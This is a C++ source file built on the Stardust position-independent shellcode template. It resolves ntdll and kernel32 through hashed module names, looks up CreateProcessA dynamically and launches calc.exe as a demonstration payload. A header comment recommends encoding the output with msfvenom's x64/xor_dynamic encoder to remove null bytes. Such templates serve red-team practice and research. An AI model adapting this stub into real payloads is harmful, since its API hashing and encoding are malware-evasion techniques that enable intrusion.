// Stardust Shellcode
// Let's all thanks Cracked5pider
// LINK: https://github.com/Cracked5pider/Stardust
// After generating you can use x64/xor_dynamic from MSFVENOM with bad bytes '\x00'

#include <common.h>
#include <constexpr.h>
#include <resolve.h>

using namespace stardust;

extern "C" auto declfn entry(
    _In_ void* args
) -> void {
    stardust::instance()
        .start(args);
}

declfn instance::instance(
    void
) {

    base.address = RipStart();
    base.length = (RipData() - base.address) + END_OFFSET;

    if (!((ntdll.handle = resolve::module(expr::hash_string<wchar_t>(L"ntdll.dll"))))) {
        return;
    }

    if (!((kernel32.handle = resolve::module(expr::hash_string<wchar_t>(L"kernel32.dll"))))) {
        return;
    }

    RESOLVE_IMPORT(ntdll);
    RESOLVE_IMPORT(kernel32);
}

auto declfn instance::start(
    _In_ void* arg
) -> void {

    decltype(CreateProcessA)* create_process = RESOLVE_API(kernel32.handle, CreateProcessA);
    decltype(WaitForSingleObject)* wait_for  = RESOLVE_API(kernel32.handle, WaitForSingleObject);
    decltype(CloseHandle)* close_handle      = RESOLVE_API(kernel32.handle, CloseHandle);

    STARTUPINFOA startup_info = {};
    startup_info.cb = sizeof( startup_info );

    PROCESS_INFORMATION process_info = {};

    // CreateProcessA may modify the command line, so it must live in a writable buffer.
    char command_line[ 32 ];
    memcpy( command_line, symbol<const char*>( "calc.exe" ), sizeof( "calc.exe" ) );

    if ( !create_process(
            nullptr,
            command_line,
            nullptr,
            nullptr,
            FALSE,
            0,
            nullptr,
            nullptr,
            &startup_info,
            &process_info ) ) {
        return;
    }

    // Block until calc.exe has terminated.
    wait_for( process_info.hProcess, INFINITE );

    close_handle( process_info.hThread );
    close_handle( process_info.hProcess );
}
